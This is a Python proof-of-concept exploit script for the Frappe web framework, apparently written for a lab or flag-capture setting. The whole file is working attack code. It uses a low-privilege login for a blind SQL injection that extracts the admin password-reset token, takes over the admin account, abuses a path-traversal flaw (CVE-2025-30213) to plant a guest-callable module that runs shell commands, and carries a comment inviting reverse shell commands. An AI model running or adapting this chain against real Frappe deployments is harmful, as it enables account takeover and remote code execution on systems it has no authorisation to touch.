#!/usr/bin/env python3
"""
PoC for the validated full chain:

1. log in as any low-priv non-Guest user
2. use frappe.desk.search.search_widget as a boolean SQLi oracle
3. trigger public reset_password() for the admin account
4. blind-extract the latest reset token from tabEmail Queue
5. redeem the token through public update_password()
6. verify that the resulting session is the target admin user
7. use CVE-2025-30213 to export a whitelisted Python module into frappe/utils
8. call the new /api/method/frappe.utils.<fresh>.pwn endpoint to read the flag
"""

from __future__ import annotations

import argparse
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request


HEX_ALPHABET = set("0123456789abcdef")
DEFAULT_BASE_URL = "http://127.0.0.1:8000"
DEFAULT_LOW_USER = "portal@example.com"
DEFAULT_LOW_PASS = "Portal123!"
DEFAULT_TARGET_USER = "admin@local.host"
DEFAULT_NEW_PASSWORD = "ResetChain123!"
DEFAULT_SEARCH_TXT = "Us"
CMD = "id" #Your rev shell commands goes here


class FrappeClient:
    def __init__(self, base_url: str):
        self.base_url = base_url.rstrip("/")
        self.cookies = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(self.cookies)
        )

    def request(
        self,
        path: str,
        *,
        method: str = "GET",
        params: dict[str, str] | None = None,
        data: dict[str, str] | None = None,
        json_data: dict | None = None,
        headers: dict[str, str] | None = None,
        timeout: float = 15.0,
    ) -> tuple[int, str]:
        url = self.base_url + path
        if params:
            url += "?" + urllib.parse.urlencode(params)

        payload = None
        request_headers = {"Accept": "application/json"}
        if headers:
            request_headers.update(headers)
        if data is not None:
            payload = urllib.parse.urlencode(data).encode()
            request_headers["Content-Type"] = "application/x-www-form-urlencoded"
        elif json_data is not None:
            payload = json.dumps(json_data).encode()
            request_headers["Content-Type"] = "application/json"

        req = urllib.request.Request(url, data=payload, headers=request_headers, method=method)

        try:
            with self.opener.open(req, timeout=timeout) as resp:
                body = resp.read().decode("utf-8", errors="replace")
                status = resp.getcode()
        except urllib.error.HTTPError as exc:
            body = exc.read().decode("utf-8", errors="replace")
            status = exc.code
        except urllib.error.URLError as exc:
            raise RuntimeError(f"request to {url} failed: {exc}") from exc

        return status, body

    def request_json(
        self,
        path: str,
        *,
        method: str = "GET",
        params: dict[str, str] | None = None,
        data: dict[str, str] | None = None,
        json_data: dict | None = None,
        headers: dict[str, str] | None = None,
        timeout: float = 15.0,
    ):
        request_url = self.base_url + path
        if params:
            request_url += "?" + urllib.parse.urlencode(params)

        status, body = self.request(
            path,
            method=method,
            params=params,
            data=data,
            json_data=json_data,
            headers=headers,
            timeout=timeout,
        )

        try:
            obj = json.loads(body)
        except json.JSONDecodeError as exc:
            raise RuntimeError(
                f"non-JSON response from {request_url}: HTTP {status}\n{body}"
            ) from exc

        if status >= 400:
            raise RuntimeError(
                f"HTTP {status} from {request_url}: {json.dumps(obj, indent=2)}"
            )

        if isinstance(obj, dict) and obj.get("exception"):
            raise RuntimeError(
                f"application error from {request_url}: {json.dumps(obj, indent=2)}"
            )

        return obj

    def request_text(
        self,
        path: str,
        *,
        method: str = "GET",
        params: dict[str, str] | None = None,
        data: dict[str, str] | None = None,
        json_data: dict | None = None,
        headers: dict[str, str] | None = None,
        timeout: float = 15.0,
    ) -> str:
        status, body = self.request(
            path,
            method=method,
            params=params,
            data=data,
            json_data=json_data,
            headers=headers,
            timeout=timeout,
        )
        if status >= 400:
            raise RuntimeError(f"HTTP {status} from {self.base_url + path}: {body}")
        return body


def log(msg: str) -> None:
    print(f"[*] {msg}", file=sys.stderr, flush=True)


def ok(msg: str) -> None:
    print(f"[+] {msg}", file=sys.stderr, flush=True)


def fail(msg: str) -> None:
    raise RuntimeError(msg)


def login(client: FrappeClient, username: str, password: str) -> None:
    log(f"logging in as low-priv user {username}")
    resp = client.request_json(
        "/api/method/login",
        method="POST",
        data={"usr": username, "pwd": password},
    )
    if "full_name" not in resp:
        fail(f"unexpected login response: {resp}")
    ok(f"low-priv login succeeded as {username}")


def get_logged_user(client: FrappeClient) -> str:
    resp = client.request_json("/api/method/frappe.auth.get_logged_user")
    user = resp.get("message")
    if not isinstance(user, str):
        fail(f"unexpected get_logged_user response: {resp}")
    return user


def trigger_reset(base_url: str, target_user: str) -> None:
    log(f"triggering public reset_password() for {target_user}")
    guest = FrappeClient(base_url)
    guest.request_json(
        "/api/method/frappe.core.doctype.user.user.reset_password",
        method="POST",
        data={"user": target_user},
    )
    ok("password reset flow triggered")


class BlindSQLi:
    def __init__(self, client: FrappeClient, search_txt: str):
        self.client = client
        self.search_txt = search_txt

        reset_message_expr = (
            "(select message from `tabEmail Queue` "
            "where message like '%update-password%' "
            "order by creation desc limit 1)"
        )
        decoded_message_expr = (
            f"replace(replace({reset_message_expr}, '=3D', '='), "
            "concat('=', char(13), char(10)), '')"
        )
        self.token_expr = (
            f"substring({decoded_message_expr}, "
            f"locate('key=', {decoded_message_expr}) + 4, 56)"
        )

    def boolean_oracle(self, predicate: str) -> bool:
        filters = json.dumps([f"1=1 AND ({predicate})"])
        resp = self.client.request_json(
            "/api/method/frappe.desk.search.search_widget",
            params={
                "doctype": "DocType",
                "txt": self.search_txt,
                "page_length": "1",
                "filters": filters,
            },
        )
        message = resp.get("message")
        if not isinstance(message, list):
            fail(f"unexpected search_widget response: {resp}")
        return bool(message)

    def sanity_check(self) -> None:
        log("sanity-checking the boolean oracle")
        if not self.boolean_oracle("1=1"):
            fail("oracle sanity check failed: 1=1 returned false")
        if self.boolean_oracle("1=0"):
            fail("oracle sanity check failed: 1=0 returned true")
        ok("boolean oracle is stable")

    def wait_for_reset_email(self, timeout: float = 30.0, interval: float = 1.0) -> None:
        log("waiting for a reset email to appear in tabEmail Queue")
        deadline = time.time() + timeout
        predicate = f"length(({self.token_expr})) = 56"
        while time.time() < deadline:
            if self.boolean_oracle(predicate):
                ok("latest queued reset token is present")
                return
            time.sleep(interval)
        fail("timed out waiting for a reset email with a 56-character token")

    def extract_hex_char(self, position: int) -> str:
        lo, hi = 48, 102
        while lo < hi:
            mid = (lo + hi) // 2
            predicate = (
                f"ifnull(ascii(substr(({self.token_expr}), {position}, 1)), 0) > {mid}"
            )
            if self.boolean_oracle(predicate):
                lo = mid + 1
            else:
                hi = mid

        ch = chr(lo)
        if ch not in HEX_ALPHABET:
            fail(f"position {position} resolved to non-hex character {ch!r}")

        confirm = f"ascii(substr(({self.token_expr}), {position}, 1)) = {lo}"
        if not self.boolean_oracle(confirm):
            fail(f"failed to confirm extracted character at position {position}")

        return ch

    def extract_token(self) -> str:
        log("blind-extracting the 56-character reset token from tabEmail Queue")
        token_chars: list[str] = []
        for position in range(1, 57):
            ch = self.extract_hex_char(position)
            token_chars.append(ch)
            print(f"\r[+] token: {''.join(token_chars)}", end="", file=sys.stderr, flush=True)
        print(file=sys.stderr)
        token = "".join(token_chars)
        ok(f"recovered reset token: {token}")
        return token


def redeem_reset(base_url: str, token: str, new_password: str) -> FrappeClient:
    log("redeeming the reset token through public update_password()")
    client = FrappeClient(base_url)
    resp = client.request_json(
        "/api/method/frappe.core.doctype.user.user.update_password",
        method="POST",
        data={"new_password": new_password, "key": token},
    )
    if "home_page" not in resp:
        fail(f"unexpected update_password response: {resp}")
    ok("token redemption succeeded")
    return client


def get_csrf_token(client: FrappeClient) -> str:
    log("fetching CSRF token from /app")
    body = client.request_text("/app", headers={"Accept": "text/html"})
    match = re.search(r'frappe\.csrf_token = "([^"]+)"', body)
    if not match:
        fail("failed to extract CSRF token from /app")
    token = match.group(1)
    ok("CSRF token acquired")
    return token


def create_doc(
    client: FrappeClient,
    csrf_token: str,
    doctype: str,
    payload: dict,
) -> dict:
    resp = client.request_json(
        f"/api/resource/{urllib.parse.quote(doctype, safe='')}",
        method="POST",
        json_data=payload,
        headers={"X-Frappe-CSRF-Token": csrf_token},
    )
    data = resp.get("data")
    if not isinstance(data, dict):
        fail(f"unexpected create_doc response for {doctype}: {resp}")
    return data


def export_rce_module(client: FrappeClient, csrf_token: str) -> tuple[str, str]:
    log("building a fresh CVE-2025-30213 export chain")
    suffix = f"{time.time_ns() & 0xFFFFFFFF:08x}"
    package_docname = f"zz-safe-pkg-{suffix}"
    package_name = f"zzsafe_{suffix}"
    module_leaf = f"zzrce_{suffix}"
    module_name = f"../../../../apps/frappe/frappe/utils/{module_leaf}"
    server_script_name = f"../../{module_leaf}/__init__"
    release_patch = int(suffix[:6], 16) % 900000 + 100000

    create_doc(
        client,
        csrf_token,
        "Package",
        {
            "doctype": "Package",
            "name": package_docname,
            "package_name": package_name,
            "readme": f"# {package_docname}",
        },
    )
    ok(f"created Package {package_docname}")

    create_doc(
        client,
        csrf_token,
        "Module Def",
        {
            "doctype": "Module Def",
            "module_name": module_name,
            "custom": 1,
            "package": package_docname,
            "app_name": "frappe",
        },
    )
    ok(f"created custom Module Def targeting frappe.utils.{module_leaf}")

    payload = (
        "import frappe\n"
        "import subprocess\n\n"
        f"CMD = {CMD!r}\n"
        "@frappe.whitelist(allow_guest=True)\n"
        "def pwn():\n"
        f"    completed = subprocess.run({CMD!r}, capture_output=True, text=True, check=False, shell=True)\n"
        "    output = completed.stdout if completed.stdout else completed.stderr\n"
        "    return output.strip() or f'exit={completed.returncode}'\n"
    )
    create_doc(
        client,
        csrf_token,
        "Server Script",
        {
            "doctype": "Server Script",
            "name": server_script_name,
            "module": module_name,
            "script_type": "DocType Event",
            "reference_doctype": "Website Theme",
            "doctype_event": "Before Save",
            "script": payload,
        },
    )
    ok(f"created Server Script {server_script_name}")

    release = create_doc(
        client,
        csrf_token,
        "Package Release",
        {
            "doctype": "Package Release",
            "package": package_docname,
            "publish": 1,
            "major": 1,
            "minor": 1,
            "patch": release_patch,
        },
    )
    ok(f"published Package Release {release['name']}")
    return module_leaf, release["name"]


def trigger_rce(base_url: str, module_leaf: str) -> str:
    log(f"calling exported endpoint frappe.utils.{module_leaf}.pwn")
    guest = FrappeClient(base_url)
    resp = guest.request_json(f"/api/method/frappe.utils.{module_leaf}.pwn")
    flag = resp.get("message")
    if not isinstance(flag, str):
        fail(f"unexpected RCE response: {resp}")
    ok("RCE succeeded")
    return flag


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Exploit the validated full Frappe chain from low-priv auth to RCE."
    )
    parser.add_argument("--base-url", default=DEFAULT_BASE_URL, help="Base target URL")
    parser.add_argument(
        "--low-user",
        default=DEFAULT_LOW_USER,
        help="Low-priv authenticated username (Website User is enough)",
    )
    parser.add_argument(
        "--low-pass",
        default=DEFAULT_LOW_PASS,
        help="Password for the low-priv authenticated user",
    )
    parser.add_argument(
        "--target-user",
        default=DEFAULT_TARGET_USER,
        help="Account to reset and take over",
    )
    parser.add_argument(
        "--new-password",
        default=DEFAULT_NEW_PASSWORD,
        help="New password to set when redeeming the reset token",
    )
    parser.add_argument(
        "--search-txt",
        default=DEFAULT_SEARCH_TXT,
        help="Stable DocType search prefix used by the boolean oracle",
    )
    return parser.parse_args()


def main() -> int:
    args = parse_args()

    low = FrappeClient(args.base_url)
    login(low, args.low_user, args.low_pass)

    current_user = get_logged_user(low)
    if current_user != args.low_user:
        fail(f"expected low-priv session for {args.low_user}, got {current_user}")

    sqli = BlindSQLi(low, args.search_txt)
    sqli.sanity_check()

    trigger_reset(args.base_url, args.target_user)
    sqli.wait_for_reset_email()
    token = sqli.extract_token()

    admin = redeem_reset(args.base_url, token, args.new_password)
    admin_user = get_logged_user(admin)
    if admin_user != args.target_user:
        fail(f"expected admin takeover of {args.target_user}, got {admin_user}")

    ok(f"admin takeover complete: {admin_user}")
    csrf_token = get_csrf_token(admin)
    module_leaf, release_name = export_rce_module(admin, csrf_token)
    cmd_out= trigger_rce(args.base_url, module_leaf)

    print(f"target={args.base_url}")
    print(f"admin_user={admin_user}")
    print(f"new_password={args.new_password}")
    print(f"reset_token={token}")
    print(f"rce_module=frappe.utils.{module_leaf}")
    print(f"package_release={release_name}")
    print(f"cmd_out={cmd_out}")
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main())
    except Exception as exc:
        print(f"[!] {exc}", file=sys.stderr)
        raise SystemExit(1)
